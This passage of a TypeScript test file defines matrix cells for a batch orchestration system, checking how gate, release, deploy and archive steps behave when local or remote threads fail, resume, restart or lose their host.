  const ROUND39: Cell[] = [
    // B R36-S3: a thread of the cycle starts a new turn, its harness booting: not placement.
    {
      id: 'M-B38c',
      name: 'a thread of the cycle takes a follow-up while the gate runs, its harness booting: not placement, so the release runs; done waits for its work, then once',
      holder: 'C',
      opts: { steps: [S.land, S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        R33.w = t.w
        R33.gating = false
        let open!: () => void
        R33.gate = new Promise<void>((r) => (open = r))
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => R33.gating)
        t.set({ status: 'starting' })
        void t.b.review('m')
        await settle()
        R33.gate = null
        open()
        await settle()
        expect(t.runs()).toEqual(['gate', 'release'])
        expect(t.done()).toBe(0)
        t.set({ status: 'idle' })
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    // B R36-S3: a kept child whose brief is stored and whose harness boots has joined: one new cycle.
    {
      id: 'M-B39c',
      name: 'a kept far child handed off into its harness boot has joined: one new cycle once it is done; the command twice, done once',
      holder: 'C',
      opts: { steps: [S.land, shell('post', 'echo post'), S.gate, S.release], deps: heldGate() },
      run: async (t) => {
        R33.w = t.w
        R33.gating = false
        let open!: () => void
        R33.gate = new Promise<void>((r) => (open = r))
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => R33.gating)
        t.remote.records.push(far('y2', { status: 'starting', placing: true }))
        void t.b.review('m')
        await settle()
        R33.gate = null
        open()
        await settle()
        const y2 = t.remote.records.find((r) => r.sessionId === 'y2')!
        delete y2.placing
        void t.b.review('m')
        await settle()
        y2.status = 'idle'
        await t.look()
        await until(() => t.done() === 1).catch(() => {})
        expect(t.shells.filter((c) => c === 'echo post')).toHaveLength(2)
      },
      expect: { runs: ['gate', 'gate', 'release'], done: 1 }
    }
  ]
  /** The round-40 cells (B-end-matrix.md "Round 40"). */
  const ROUND40: Cell[] = [
    // B R37-S1: the completion's read finds the host of a start in placement out of reach.
    {
      id: 'M-B40c',
      name: "archive mode: a far start admitted while the completion's first archive waits, then its host out of reach at the completion's reads: the board marks the outage and the master hears it once; back and refusing it, the batch is done once",
      holder: 'C',
      opts: { steps: [S.land, S.release], then: 'archive-children', second: true },
      run: async (t) => {
        let open!: () => void
        const hold = new Promise<void>((r) => (open = r))
        let holding = false
        const act = t.remote.act
        t.remote.act = async (m: string, action: string, ids?: readonly string[], o?: { atRest?: boolean }) => {
          if (action === 'archive' && ids?.some((i) => i.endsWith(':x1')) && !holding) {
            holding = true
            await hold
          }
          return act(m, action, ids, o)
        }
        t.b.landed(t.w.landed('a'))
        void t.b.review('m')
        await until(() => holding)
        t.remote.records.push(far('y2', { status: 'starting', placing: true }))
        open()
        await settle()
        expect(t.done()).toBe(0)
        // Its host goes to sleep: three reads of the host watch find it out of reach.
        t.remote.down([MACID])
        for (let i = 0; i < 3; i++) {
          t.b.checkHosts()
          await settle()
        }
        expect(t.b.get('m').children?.find((c) => c.sessionId === 'y2')?.linkDown).toBe(true)
        expect(t.told('out of reach')).toBe(1)
        expect(t.done()).toBe(0)
        // Back, and it refused the start meanwhile: the next read hears it and the batch ends.
        t.remote.down([])
        t.remote.onRefresh = () => {
          t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
          t.remote.onRefresh = null
        }
        t.b.checkHosts()
        await until(() => t.done() === 1).catch(() => {})
      },
      expect: { runs: ['release'], done: 1 }
    }
  ]
  const R25 = { merge: null as Promise<void> | null, merging: false }
  const ROUND25: Cell[] = [
    // R13-S1: a merge is one act. Checked once where it starts (landHeld reads `live` there); in flight (its post-merge
    // hook) when he unpins, its move, push and receipt finish, and the next act waits for the pin.
    ...(['L', 'C', 'O'] as const).map((h): Cell => {
      const merged: string[] = []
      const inFlight = async (branch: string): Promise<void> => {
        if (R25.merge) {
          R25.merging = true
          await R25.merge
        }
        merged.push(branch)
      }
      return {
        id: `M-C6${h === 'L' ? '' : h.toLowerCase()}`,
        name: 'a held merge in flight (its post-merge hook) when he unpins the master: the merge finishes, pushed and counted; the next act waits; pinned again, gate and release once',
        holder: h,
        opts: {
          land: 'all-at-once',
          deps: {
            // As the real landHeld: the master read once where the merge starts, never inside it.
            landHeld: async (_thread: SessionMeta, held: { branch: string; head: string }, o: { live?: () => void; atTurn?: () => void }) => {
              o.atTurn?.()
              o.live?.()
              await inFlight(held.branch)
              return { sha: held.head, merged: true, pushed: true, rebased: false }
            },
            // As the real one: the master read at the first write, then the move and its post-merge hook.
            mergeFromOrigin: async (_cwd: string, branch: string, _t: string, _p: boolean, _e?: string, _s?: AbortSignal, live?: () => void) => {
              live?.()
              await inFlight(branch)
              return { sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true }
            }
          } as unknown as Partial<BatchesDeps>
        },
        run: async (t) => {
          merged.length = 0
          R25.merging = false
          let open!: () => void
          R25.merge = new Promise<void>((r) => (open = r))
          holdFrom(t, h)
          void t.b.review('m')
          await until(() => R25.merging)
          masterGone(t, 'unpinned', true)
          open()
          await settle()
          const branch = h === 'L' ? 'a-follow' : 'far-follow'
          expect(merged).toEqual([branch])
          expect(t.b.get('m').held).toEqual([])
          expect(t.runs()).toEqual([])
          R25.merge = null
          masterGone(t, 'unpinned', false)
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(merged).toEqual([branch])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R11-S4: two each-landing commands queued in their line when he unpins the master.
    ...ALL_HOLDERS.map((h): Cell => {
      const q = new GateQueue()
      const ran: string[] = []
      return {
        id: `M-B20${SFX[h]}`,
        name: 'two each-landing commands queued in their line when he unpins the master: neither runs while he is away; pinned again, each runs once',
        holder: h,
        opts: {
          steps: [S.land, S.gate, S.release, shell('one', 'one', { when: 'each-landing' }), shell('two', 'two', { when: 'each-landing' })],
          deps: { queue: q, shell: (cmd: string) => (ran.push(cmd), { done: Promise.resolve({ code: 0, signal: null }), stop: () => {} }) } as Partial<BatchesDeps>
        },
        run: async (t) => {
          ran.length = 0
          // Another run holds the commands' line (their cwd's repo).
          let free!: () => void
          void onLine(q, tmpdir(), 'another batch', () => new Promise<void>((r) => (free = r)))
          t.b.landed(t.w.landed('a'))
          await until(() => q.labels.some((l) => l.startsWith('One')))
          masterGone(t, 'unpinned', true)
          free()
          await settle()
          expect(ran).toEqual([])
          masterGone(t, 'unpinned', false)
          await t.look()
          await until(() => t.done() === 1).catch(() => {})
          expect(ran).toEqual(['one', 'two'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R11-S5: Deploy to an older box, its bound request refused while he unpins the master: no plain retry.
    ...ALL_HOLDERS.map((h): Cell => {
      const asked: string[] = []
      let refuse: Promise<void> | null = null
      const peer = new PeerDeploy({
        links: () => [{ id: 'box', name: 'The box' }],
        link: () =>
          (async (method: string, params: { ref?: string; id?: string }) => {
            if (method === 'host.deploy') {
              asked.push(params.ref!)
              if (params.ref!.includes('@')) {
                if (refuse) await refuse
                throw new Error("refused ref 'master@x': master or a v1.0.N tag only")
              }
              return { job: 'deploy', phase: 'running', target: params.ref, id: params.id, startedAt: 1, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
            }
            if (method === 'host.deployStatus') return { job: 'deploy', phase: 'idle', target: null, startedAt: null, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
            if (method === 'host.log') return { text: '', status: { job: 'deploy', phase: 'running', target: 'master', startedAt: 1, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' } }
            return null
          }) as never,
        log: () => {}
      })
      return {
        id: `M-B21${SFX[h]}`,
        name: 'Deploy to an older box, its bound request refused while he unpins the master: no plain retry, Deploy owed; pinned again, one accepted request',
        holder: h,
        opts: { steps: [S.land, S.gate, S.release, S.deploy], deps: { deploy: peer as unknown as BatchesDeps['deploy'] } as Partial<BatchesDeps> },
        run: async (t) => {
          asked.length = 0
          let open!: () => void
          refuse = new Promise<void>((r) => (open = r))
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await until(() => asked.length === 1)
          masterGone(t, 'unpinned', true)
          open()
          await settle()
          // Refused, and no plain request after it.
          expect(asked.filter((r) => !r.includes('@'))).toEqual([])
          refuse = null
          masterGone(t, 'unpinned', false)
          void t.b.review('m')
          await until(() => asked.some((r) => !r.includes('@'))).catch(() => {})
          await settle()
          expect(asked.filter((r) => !r.includes('@'))).toEqual(['master'])
        },
        expect: { runs: ['gate', 'release'], done: 0 }
      }
    }),
    // B R35-S3: the same refusal held while a far start is admitted: the plain retry waits for the saved end.
    (() => {
      const asked: string[] = []
      let refuse: Promise<void> | null = null
      const peer = new PeerDeploy({
        links: () => [{ id: 'box', name: 'The box' }],
        link: () =>
          (async (method: string, params: { ref?: string; id?: string }) => {
            if (method === 'host.deploy') {
              asked.push(params.ref!)
              if (params.ref!.includes('@')) {
                if (refuse) await refuse
                throw new Error("refused ref 'master@x': master or a v1.0.N tag only")
              }
              return { job: 'deploy', phase: 'running', target: params.ref, id: params.id, startedAt: 1, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
            }
            if (method === 'host.deployStatus') return { job: 'deploy', phase: 'idle', target: null, startedAt: null, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
            if (method === 'host.log') return { text: '', status: { job: 'deploy', phase: 'running', target: 'master', startedAt: 1, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' } }
            return null
          }) as never,
        log: () => {}
      })
      return {
        id: 'M-B37c',
        name: "Deploy to an older box, its bound request refused while the master's far start is in placement: no plain retry; refused, the saved end goes on and the plain request goes once",
        holder: 'C',
        opts: { steps: [S.land, S.gate, S.release, S.deploy], deps: { deploy: peer as unknown as BatchesDeps['deploy'] } as Partial<BatchesDeps> },
        run: async (t) => {
          asked.length = 0
          let open!: () => void
          refuse = new Promise<void>((r) => (open = r))
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await until(() => asked.length === 1)
          t.remote.records.push(far('y2', { status: 'running', pending: true }))
          open()
          await settle()
          expect(asked.filter((r) => !r.includes('@'))).toEqual([])
          refuse = null
          t.remote.records.splice(t.remote.records.findIndex((r) => r.sessionId === 'y2'), 1)
          t.b.schedule('m')
          await until(() => asked.some((r) => !r.includes('@'))).catch(() => {})
          await settle()
          expect(asked.filter((r) => !r.includes('@'))).toEqual(['master'])
        },
        expect: { runs: ['gate', 'release'], done: 0 }
      } as Cell
    })()
  ]
  const CELLS: Cell[] = [
    // A. Armed, before the gate.
    {
      id: 'M-A1', name: 'a thread here settles clean: the end runs once', holder: 'L',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle' }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-A2', name: 'a thread here settles failed: blocked and told once, nothing runs', holder: 'L',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle', failure: FAILED }); await t.look(); await t.look() },
      expect: { runs: [], done: 0, told: [[`The batch cannot finish: ${HERE_FAILED}`, 1]], open: true }
    },
    {
      id: 'M-A3', name: 'a thread here fails, then retries clean: told once, then the end runs once', holder: 'L',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle', failure: FAILED }); await t.look(); t.set({ status: 'running', failure: null }); await t.look(); t.set({ status: 'idle' }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1, told: [[`The batch cannot finish: ${HERE_FAILED}`, 1]] }
    },
    {
      id: 'M-A4', name: 'a thread here fails, retries and fails again: told once, not at each failed retry', holder: 'L',
      run: async (t) => {
        t.set({ status: 'running' }); await t.end()
        t.set({ status: 'idle', failure: FAILED }); await t.look()
        t.set({ status: 'running', failure: null }); await t.look()
        t.set({ status: 'idle', failure: FAILED }); await t.look()
      },
      expect: { runs: [], done: 0, told: [[`The batch cannot finish: ${HERE_FAILED}`, 1]] }
    },
    {
      id: 'M-A5', name: 'a far thread settles clean: the read says idle, the end runs once', holder: 'C',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle' }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-A6', name: 'a far thread settles failed: its read says failed, blocked and told once', holder: 'C',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle', failed: true }); await t.look(); await t.look() },
      expect: { runs: [], done: 0, told: [[`The batch cannot finish: ${FAR_FAILED}`, 1]] }
    },
    {
      id: 'M-A11', name: 'a far thread failed, then its retry settles clean (still idle): the wake the settle brings reads its host, and the end runs once', holder: 'C',
      run: async (t) => {
        t.set({ status: 'idle', failed: true }); await t.end()
        // Its host now says no failure; the settle's wake (crossHostAgents `batchChanged`, R12-S1) is the only event.
        t.set({ failed: false }); t.b.schedule('m'); await settle()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [[`The batch cannot finish: ${FAR_FAILED}`, 1]] }
    },
    {
      id: 'M-A7', name: 'a thread here at work on a follow-up: the end waits, no news', holder: 'L',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); await t.look() },
      expect: { runs: [], done: 0, told: [['batch thread', 0]], open: true }
    },
    {
      id: 'M-A8', name: 'a far host drops, then returns: told it waits once, then the end runs once', holder: 'C',
      run: async (t) => { t.remote.down([MACID]); await t.end(); await t.watch(); t.remote.down([]); await t.watch() },
      expect: { runs: ['gate', 'release'], done: 1, told: [["The batch's end waits", 1]] }
    },
    {
      id: 'M-A9', name: 'a far thread its host resumes by itself: not done, not told; the end runs once it resumes', holder: 'C',
      run: async (t) => { t.set({ resumes: true }); await t.end(); await t.look(); t.set({ resumes: false }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-A10', name: 'the host restarts with the batch armed and every thread done: boot looks, and the end runs once', holder: 'L',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.b.dispose(); t.set({ status: 'idle' }); await t.restart() },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    // B. A step running.
    {
      id: 'M-B1', name: 'a thread here lands while the release runs: a new cycle gates and releases it, done once', holder: 'L',
      run: async (t) => { await t.end(() => t.b.landed(t.w.landed('h'))) ; await until(() => t.done() === 1).catch(() => {}) },
      expect: { runs: ['gate', 'release', 'gate', 'release'], done: 1 }
    },
    {
      id: 'M-B2', name: 'a far host drops while the release runs: quiet at the first read, told at the second, done once it answers', holder: 'C',
      run: async (t) => { await t.end(() => t.remote.down([MACID])); const quiet = t.told('is out of reach'); await t.watch(); expect(quiet).toBe(0); t.remote.down([]); await t.watch() },
      expect: { runs: ['gate', 'release'], done: 1, told: [[`${OWED}: batch thread "Far x1" (${MACID}:x1) on Landon Mac is out of reach`, 1]] }
    },
    {
      id: 'M-B3', name: 'a batch_gate asked while the steps run is refused in words', holder: 'L',
      run: async (t) => {
        let said = ''
        await t.end(() => void t.b.gate(t.w.sessions.get('m')!).then((r) => (said = r)))
        expect(said).toContain("The batch's own steps are running, nothing new started")
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B4', name: 'a hard stop between the gate\'s pass and the release\'s start: boot resumes from the gate, done once', holder: 'L',
      run: async (t) => { await t.end(); await t.bootFrom((r) => step(r, 'gate') === 'passed' && step(r, 'release') === 'pending') },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B5', name: 'a land-only end: the land row carries the owed word, and boot from it says done once', holder: 'L',
      opts: { steps: [S.land] },
      run: async (t) => { await t.end(); await t.bootFrom((r) => step(r, 'land') === 'passed') },
      expect: { runs: [], done: 1 }
    },
    // C. A step passed, its retry not yet decided.
    {
      id: 'M-C2', name: 'the gate is last and its first pass comes back advanced: that pass carries no owed word and goes back to pending; the accepted second pass carries it', holder: 'L',
      opts: { steps: [S.land, S.gate], deps: { revParse: async () => C1.tip } },
      run: async (t) => {
        await advancedGate(t)
        const rows = t.writes.map((v) => JSON.parse(v) as { steps: { id: string; status: string }[]; phase?: { at: string } })
        const firstPass = rows.findIndex((r, i) => i > rows.findIndex((x) => step(x, 'gate') === 'running') && step(r, 'gate') !== 'running')
        expect(step(rows[firstPass], 'gate')).toBe('pending')
        expect(rows[firstPass].phase?.at).not.toBe('owed')
        const accepted = rows.findIndex((r) => step(r, 'gate') === 'passed')
        expect(rows[accepted].phase?.at).toBe('owed')
      },
      expect: { runs: ['gate', 'gate'], done: 1 }
    },
    {
      id: 'M-C1', name: 'the gate is last and its first pass comes back advanced: boot from that write goes again, done once', holder: 'L',
      opts: { steps: [S.land, S.gate], deps: { revParse: async () => C1.tip } },
      run: async (t) => {
        await advancedGate(t)
        // The first gate write after it began that is not `running`: the first pass, before the round.
        const began = t.writes.findIndex((v) => step(JSON.parse(v), 'gate') === 'running')
        await t.bootFrom((r, i) => i > began && step(r, 'gate') !== 'running')
      },
      expect: { runs: ['gate'], done: 1 }
    },
    // D. Steps after a deploy.
    {
      id: 'M-D1', name: 'a step after the deploy fails: the master hears it, the phase goes, and a restart runs nothing', holder: 'L',
      opts: { steps: [S.land, S.gate, S.release, S.deploy, shell('smoke', 'false')] },
      run: async (t) => { await t.end(); await until(() => t.w.deploy.requested.length === 1); t.w.deploy.exit(0); await until(() => t.failed('Smoke') === 1); await t.restart() },
      expect: { runs: ['gate', 'release'], done: 0, failed: [['Smoke', 1]], open: false }
    },
    // E. Last word owed.
    {
      id: 'M-E1', name: 'owed, a thread here settles clean: done once', holder: 'L',
      run: async (t) => { await t.end(() => t.set({ status: 'running' })); t.set({ status: 'idle' }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-E2', name: 'owed, a thread here settles failed: told once in the owed words', holder: 'L',
      run: async (t) => { await t.end(() => t.set({ status: 'running' })); t.set({ status: 'idle', failure: FAILED }); await t.look(); await t.look() },
      expect: { runs: ['gate', 'release'], done: 0, told: [[`${OWED}: ${HERE_FAILED}`, 1]], open: true }
    },
    {
      id: 'M-E3', name: 'owed, a far thread fails, then retries clean: told once, then done once', holder: 'C',
      run: async (t) => { await t.end(() => t.set({ status: 'running' })); t.set({ status: 'idle', failed: true }); await t.look(); t.set({ failed: false }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1, told: [[`${OWED}: ${FAR_FAILED}`, 1]] }
    },
    {
      id: 'M-E4', name: 'owed, a thread here fails, retries and fails again: told once, not at each failed retry', holder: 'L',
      run: async (t) => {
        await t.end(() => t.set({ status: 'running' }))
        t.set({ status: 'idle', failure: FAILED }); await t.look()
        t.set({ status: 'running', failure: null }); await t.look()
        t.set({ status: 'idle', failure: FAILED }); await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 0, told: [[`${OWED}: ${HERE_FAILED}`, 1]] }
    },
    {
      id: 'M-E5', name: 'owed, two hosts down: none told at the first read, each told at its second, done once both answer', holder: 'C',
      opts: { second: true },
      run: async (t) => { await t.end(() => t.remote.down([MACID, OTHER])); const quiet = t.told('is out of reach'); await t.watch(); expect(quiet).toBe(0); t.remote.down([]); await t.watch() },
      expect: { runs: ['gate', 'release'], done: 1, told: [['"Far x1"', 1], ['"Far y1"', 1]] }
    },
    {
      id: 'M-E6', name: 'owed, a far archive refused because its last turn failed: told once that it failed', holder: 'C',
      opts: { then: 'archive-children' },
      run: async (t) => {
        const act = t.remote.act
        t.remote.act = async (...args: Parameters<typeof act>) => {
          if (args[1] !== 'archive') return act(...args)
          t.remote.records[0].failed = true
          return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'its last turn failed on its host (Rate limited), so it was not archived' }], away: [] }
        }
        await t.end()
        await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 0, told: [[`${OWED}: ${FAR_FAILED}`, 1]] }
    },
    {
      id: 'M-E7', name: 'owed, a far archive refused because its host owes a resume: a wait, no wake; done once it settles', holder: 'C',
      opts: { then: 'archive-children' },
      run: async (t) => {
        const act = t.remote.act
        let once = true
        t.remote.act = async (...args: Parameters<typeof act>) => {
          if (args[1] !== 'archive' || !once) return act(...args)
          once = false
          return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'it is at work again on its host (owed a resume after a usage limit), so it was not archived' }], away: [] }
        }
        await t.end()
        await t.watch()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-E9', name: 'owed, a batch_gate lost at boot: told it was lost; the owed word stays, and the completion runs once with the archive', holder: 'L',
      opts: { then: 'archive-children' },
      run: async (t) => {
        await t.end(() => t.set({ status: 'running' }))
        t.hang(true)
        await t.b.gate(t.w.sessions.get('m')!, { release: false })
        await settle()
        await t.restart()
        t.set({ status: 'idle' }); await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, failed: [['It was your batch_gate run', 1]], check: (t) => {
        const report = t.w.reports.find((r) => r.text.includes('The batch is done'))!.text
        expect(report).toContain('release-277 tagged')
      } }
    },
    {
      id: 'M-E10', name: 'owed, a thread here stopped on a limit this host resumes by itself: not told; done once it settles', holder: 'L',
      run: async (t) => {
        t.w.registry.resumesItself = (id: string) => id === 'h' && !!t.w.sessions.get('h')!.failure
        await t.end(() => t.set({ status: 'running' }))
        t.set({ status: 'idle', failure: FAILED }); await t.look()
        t.set({ failure: null }); await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    // Round 13: the rows and holders Sol found missing (r1/B-end-matrix.md, "Round 13").
    {
      id: 'M-A12', name: 'a far thread settled while this host was down, the land step still pending: boot reads its host afresh, and the end runs once with no further settle', holder: 'C',
      run: async (t) => {
        t.set({ status: 'running' })
        t.b.setRules('m', { steps: [S.land, S.gate, S.release] })
        await t.look()
        // It settles on its host during the restart: the cached state here still says working; its next read says idle.
        t.readSays({ status: 'idle' })
        await t.restart()
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-A13', name: 'an older host, cached idle, out of reach: no step on the stale idle; it answers idle, and the end runs once', holder: 'O',
      run: async (t) => {
        t.remote.down([MACID])
        await t.end()
        expect(t.runs()).toEqual([])
        t.remote.down([])
        await t.watch()
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-A14', name: 'an older host, cached idle, its read says it works: no step; its next read says idle, and the end runs once', holder: 'O',
      run: async (t) => {
        t.readSays({ status: 'running' })
        await t.end()
        expect(t.runs()).toEqual([])
        t.readSays({ status: 'idle' })
        await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B6', name: 'a command before the gate, cut after the land write: boot runs the command, then gate and release, once each', holder: 'L',
      opts: { steps: [S.land, shell('prepare', 'echo prepare'), S.gate, S.release] },
      run: async (t) => {
        await t.end()
        await t.bootFrom((r) => step(r, 'land') === 'passed' && step(r, 'prepare') === 'pending')
        expect(t.shells).toEqual(['echo prepare'])
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B7', name: 'a command between the gate and the release, cut after it passed: the gate alone runs again to bind the release, the command does not', holder: 'L',
      opts: { steps: [S.land, S.gate, shell('smoke', 'echo smoke'), S.release] },
      run: async (t) => {
        await t.end()
        await t.bootFrom((r) => step(r, 'smoke') === 'passed' && step(r, 'release') === 'pending')
        expect(t.shells).toEqual([])
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B8', name: 'a new cycle over the earlier run\'s green rows, cut after its land write: boot gates and releases the new landing', holder: 'C',
      run: async (t) => {
        // The first cycle ends owed (x1 took a follow-up); in the owed pass's read, x1's landing comes in.
        await t.end(() => t.set({ status: 'running' }))
        t.remote.onRefresh = () => {
          t.remote.onRefresh = null
          Object.assign(t.remote.records[0], { status: 'idle' })
          t.b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far-branch', target: 'master', subjects: ['x1: far work'], sha: 'abc' })
        }
        const before = t.writes.length
        await t.watch()
        // The new cycle's land write, while the old gate and release rows are still green.
        await t.bootFrom((r, i) => i >= before && step(r, 'land') === 'passed' && step(r, 'gate') === 'passed' && (r as { phase?: { at: string } }).phase?.at === 'steps')
      },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-B9', name: 'a batch with nothing to land, cut after its land write: no gate, no release, its shell step once', holder: 'L',
      opts: { research: true, steps: [S.land, S.gate, S.release, shell('note', 'echo note')] },
      run: async (t) => {
        await t.look()
        await t.bootFrom((r) => step(r, 'land') === 'passed' && step(r, 'note') === 'pending')
        expect(t.shells).toEqual(['echo note'])
      },
      expect: { runs: [], done: 1 }
    },
    {
      id: 'M-E11', name: 'owed, a far prototype\'s archive refused because its host owes a resume: no wake and no archive across a watch; it settles, one completion', holder: 'P',
      opts: { then: 'archive-children' },
      run: async (t) => {
        const act = t.remote.act
        let owed = true
        let refused = 0
        t.remote.act = async (...args: Parameters<typeof act>) => {
          if (args[1] !== 'archive' || !owed) return act(...args)
          refused++
          t.remote.records[0].resumes = true
          return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'it is at work again on its host (owed a resume after a usage limit), so it was not archived' }], away: [] }
        }
        await t.end()
        await t.watch()
        // Refused at the end, and not tried again across the watch while its host still owes the resume.
        expect(refused).toBe(1)
        expect(t.remote.acts.filter((a) => a.action === 'archive')).toEqual([])
        expect(t.done()).toBe(0)
        owed = false
        t.remote.records[0].resumes = false
        await t.watch()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-OLD2', name: 'an old row (rounds 10 to 11): phase owed with its line and ran: boot completes once with that line', holder: 'L',
      run: async (t) => {
        const passed = (id: string, endedAt: number) => ({ id, status: 'passed', detail: 'passed', at: 1, startedAt: endedAt - 1, endedAt, log: [] })
        await t.bootRow({ phase: { at: 'owed', archived: 0, line: '1 of 2 landed, gate passed, release-276 tagged', ran: ' (gate and release passed)' }, steps: [passed('land', 1), passed('gate', 2), passed('release', 3)] })
      },
      expect: { runs: [], done: 1, check: (t) => expect(t.w.reports.find((r) => r.text.includes('The batch is done'))!.text).toContain('release-276 tagged') }
    },
    // Round 14 (r1/B-end-matrix.md, "Round 14"): a prototype on each holder, the record's cursor, the box's version wait,
    // a manual run cut before its report.
    {
      id: 'M-A15', name: 'a far prototype failed for good (no resume owed), at rest: done, and the end runs once, no report', holder: 'P',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle', failed: true }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-A15o', name: 'a prototype on an older host, at rest after a failed turn (its host says nothing of it): the end runs once', holder: 'OP',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle' }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1 }
    },
    {
      id: 'M-A15l', name: 'a prototype here whose turn failed, at rest: done, and the end runs once', holder: 'LP',
      run: async (t) => { t.set({ status: 'running' }); await t.end(); t.set({ status: 'idle', failure: FAILED }); await t.look() },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-A16', name: 'a far prototype owed a resume waits; the resume given up with the failure standing, it is done and the end runs once', holder: 'P',
      run: async (t) => {
        t.set({ status: 'running' }); await t.end()
        t.set({ status: 'idle', failed: true, resumes: true }); await t.look()
        expect(t.runs()).toEqual([])
        t.set({ resumes: false }); await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
    },
    {
      id: 'M-A17l', name: 'a prototype here owed a resume by this host waits like a far one; the resume given up with the failure standing, it is done and the end runs once', holder: 'LP',
      run: async (t) => {
        let owed = true
        t.w.registry.resumesItself = (id: string) => owed && id === 'h'
        t.set({ status: 'running' }); await t.end()
        t.set({ status: 'idle', failure: FAILED }); await t.look()
        expect(t.runs()).toEqual([])
        owed = false; await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]], check: (t) => expect(t.w.sessions.get('h')!.archived).toBeFalsy() }
    },
    {
      id: 'M-E15l', name: 'a prototype here fails while the release runs and this host owes it a resume: the last word waits, unsaid; the resume given up, done once, left unarchived', holder: 'LP',
      opts: { then: 'archive-children' },
      run: async (t) => {
        let owed = true
        t.w.registry.resumesItself = (id: string) => owed && id === 'h'
        await t.end(() => t.set({ status: 'idle', failure: FAILED }))
        expect(t.done()).toBe(0)
        owed = false; await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]], check: (t) => expect(t.w.sessions.get('h')!.archived).toBeFalsy() }
    },
    {
      id: 'M-E12', name: 'a far prototype fails for good while the release runs: done at the last word, left unarchived, the batch done once', holder: 'P',
      opts: { then: 'archive-children' },
      run: async (t) => { await t.end(() => t.set({ status: 'idle', failed: true, prototype: { pinned: 0, atWork: false, showing: 0, archivable: false } })) },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]], check: (t) => expect(t.remote.records[0].masterId).toBe('m') }
    },
    {
      id: 'M-E12o', name: 'a prototype on an older host at the last word: done once, not archived', holder: 'OP',
      opts: { then: 'archive-children' },
      run: async (t) => { await t.end(() => t.set({ status: 'idle' })) },
      expect: { runs: ['gate', 'release'], done: 1, check: (t) => expect(t.remote.records[0].masterId).toBe('m') }
    },
    {
      id: 'M-E12l', name: 'a prototype here fails while the release runs: done once, left unarchived', holder: 'LP',
      opts: { then: 'archive-children' },
      run: async (t) => { await t.end(() => t.set({ status: 'idle', failure: FAILED })) },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]], check: (t) => expect(t.w.sessions.get('h')!.archived).toBeFalsy() }
    },
    {
